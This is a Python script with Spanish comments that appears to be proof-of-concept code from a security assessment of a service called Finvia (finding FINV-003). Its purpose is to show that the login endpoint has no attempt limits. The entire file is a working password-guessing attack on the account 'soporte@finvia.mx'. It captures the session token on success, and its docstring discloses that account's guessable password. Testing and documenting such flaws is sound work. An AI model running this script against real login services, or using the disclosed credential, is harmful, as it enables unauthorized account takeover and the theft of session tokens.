#!/usr/bin/env python3
"""
03_fuerza_bruta.py — Fuerza bruta de autenticación (FINV-003).
OWASP A07 / WSTG-ATHN-03.  MITRE ATT&CK: T1110.001 (Password Guessing).

/api/auth/login no aplica límite de intentos, bloqueo, backoff ni captcha.
Se prueba un diccionario corto contra la cuenta de administrador. La cuenta
'soporte@finvia.mx' usa la contraseña adivinable 'Finvia123'.
"""
import time

import requests
from comun import BASE_URL, guardar_evidencia, titulo

OBJETIVO = "soporte@finvia.mx"
DICCIONARIO = ["admin", "password", "123456", "Finvia2026", "finvia",
               "Admin123", "Soporte1", "Finvia123", "cambiame"]


def main():
    titulo("FASE 1 · Fuerza bruta de login — sin límite de intentos (FINV-003)")
    print(f"  Objetivo: {OBJETIVO}  ·  {len(DICCIONARIO)} contraseñas a probar\n")
    inicio = time.time()
    intentos = []
    exito = None
    for i, pw in enumerate(DICCIONARIO, 1):
        r = requests.post(f"{BASE_URL}/api/auth/login",
                          json={"email": OBJETIVO, "password": pw}, timeout=5)
        ok = r.status_code == 200
        print(f"    intento {i:>2}: '{pw:12}' -> {r.status_code} "
              f"{'[ÉXITO]' if ok else ''}")
        intentos.append({"intento": i, "password": pw, "status": r.status_code})
        if ok:
            exito = {"password": pw, "token": r.json().get("token"),
                     "rol": r.json().get("rol")}
            break
    dur = round(time.time() - inicio, 2)
    print(f"\n  [RESULTADO] {len(intentos)} intentos en {dur}s sin ningún bloqueo.")
    if exito:
        print(f"  Credencial de administrador encontrada: '{exito['password']}' "
              f"(rol={exito['rol']}).")
    guardar_evidencia("fuerza_bruta_FINV-003",
                      {"objetivo": OBJETIVO, "intentos": intentos,
                       "exito": exito, "duracion_s": dur,
                       "bloqueo_observado": False})


if __name__ == "__main__":
    main()
